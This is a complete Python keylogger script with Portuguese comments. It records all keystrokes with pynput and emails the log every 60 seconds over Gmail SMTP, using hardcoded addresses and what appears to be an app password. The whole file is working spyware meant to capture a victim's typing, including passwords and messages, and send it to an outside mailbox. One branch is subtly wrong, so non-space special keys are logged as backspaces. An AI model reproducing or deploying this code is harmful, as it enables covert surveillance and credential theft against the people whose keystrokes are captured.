from pynput import keyboard 
import smtplib
from email.mime.text import MIMEText
from threading import Timer 

log = ""

#CONFIGURAÇÕES DE E-MAIL 
EMAIL_ORIGEM = "cybertest@gmail.com"
EMAIL_DESTINO= "cybertest@gmail.com"
SENHA_EMAIL = "egtx fdwc rqss kcte"

def enviar_email():
    global log 
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To']= EMAIL_DESTINO 
        
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char 
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass 

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
